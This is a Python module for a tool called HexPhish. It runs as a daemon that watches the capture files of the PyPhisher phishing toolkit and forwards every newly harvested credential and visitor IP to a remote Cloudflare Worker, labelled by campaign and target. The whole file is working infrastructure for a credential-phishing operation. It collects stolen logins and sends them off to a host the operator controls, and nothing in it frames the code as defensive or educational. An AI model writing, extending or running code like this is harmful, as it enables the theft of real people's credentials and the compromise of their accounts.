"""HexPhish watcher daemon — syncs PyPhisher's local capture files to HexPhish Cloud.

Works without modifying PyPhisher: it tails the files PyPhisher writes and queues
every new credential / IP block into the offline queue, which a background thread
flushes to the Cloudflare Worker.
"""
from __future__ import annotations

import json
import time
from pathlib import Path

from .bridge import Bridge, load_config

DEFAULT_INTERVAL = 0.5
STATE_FILENAME = "hexphish_watch_state.json"


def watch_targets(pyphisher_dir: str | Path) -> list[tuple[Path, str]]:
    """Files written by PyPhisher and what kind of event each one represents."""
    home = Path.home()
    base = Path(pyphisher_dir).expanduser().resolve()
    return [
        (base / "creds.txt", "credential"),
        (base / "ip.txt", "visit"),
        (home / ".site" / "creds.txt", "credential"),
        (home / ".site" / "ip.txt", "visit"),
        (home / ".site" / "usernames.txt", "credential"),
    ]


def load_state(state_path: Path) -> dict:
    try:
        data = json.loads(state_path.read_text(encoding="utf-8"))
        return data if isinstance(data, dict) else {}
    except (OSError, json.JSONDecodeError):
        return {}


def save_state(state_path: Path, state: dict) -> None:
    try:
        state_path.parent.mkdir(parents=True, exist_ok=True)
        tmp = state_path.with_suffix(state_path.suffix + ".tmp")
        tmp.write_text(json.dumps(state, indent=2), encoding="utf-8")
        tmp.replace(state_path)
    except OSError:
        pass


def state_path_for(cfg: dict) -> Path:
    return Path(cfg["queue_path"]).expanduser().parent / STATE_FILENAME


def scan_once(bridge: Bridge, targets: list[tuple[Path, str]], state_path: Path, log=None) -> dict:
    """Read new bytes from each target file and enqueue events."""
    state = load_state(state_path)
    pushed = 0
    seen = 0

    for file_path, kind in targets:
        key = str(file_path)
        if not file_path.is_file():
            # PyPhisher deletes ~/.site temp files after handling them.
            state[key] = 0
            continue
        try:
            size = file_path.stat().st_size
        except OSError:
            continue
        offset = int(state.get(key, 0) or 0)
        if size < offset:
            offset = 0  # file was truncated or recreated
        if size == offset:
            continue
        try:
            with file_path.open("rb") as handle:
                handle.seek(offset)
                data = handle.read(size - offset)
        except OSError:
            continue
        state[key] = offset + len(data)
        text = data.decode("utf-8", "replace").strip()
        if not text:
            continue
        seen += 1
        if kind == "credential":
            added = bridge.push_credential(text)
        else:
            added = bridge.push_visit(text)
        if added:
            pushed += 1
            if log:
                log(f"[hexphish] queued {kind} from {file_path}")

    save_state(state_path, state)
    return {"pushed": pushed, "changed": seen}


def run_daemon(pyphisher_dir: str | Path, config_path: str | None = None,
               interval: float = DEFAULT_INTERVAL, once: bool = False, log=print,
               stop_event=None) -> dict:
    cfg = load_config(config_path)
    bridge = Bridge(config=cfg)
    targets = watch_targets(pyphisher_dir)
    state_path = state_path_for(cfg)

    if once:
        result = scan_once(bridge, targets, state_path, log=log)
        flushed = bridge.flush(log=log)
        return {**result, **flushed}

    log(f"[hexphish] watcher active — {len(targets)} files, poll {interval:.2f}s")
    log(f"[hexphish] queue: {cfg['queue_path']}")
    if cfg.get("worker_url"):
        log(f"[hexphish] cloud: {cfg['worker_url']}  campaign={cfg.get('campaign') or '-'}  target={cfg.get('target') or '-'}")
    else:
        log("[hexphish] worker_url not configured — events will queue locally")
    bridge.start_flusher()

    outcome = {"sent": 0, "failed": 0}
    try:
        while stop_event is None or not stop_event.is_set():
            scan_once(bridge, targets, state_path, log=log)
            if stop_event is not None:
                stop_event.wait(max(0.05, float(interval)))
            else:
                time.sleep(max(0.05, float(interval)))
    except KeyboardInterrupt:
        log("\n[hexphish] stopping watcher…")
    finally:
        bridge.stop_flusher()
        outcome = bridge.flush(log=log)
        log(f"[hexphish] flushed: sent={outcome.get('sent', 0)} failed={outcome.get('failed', 0)}")
    return outcome
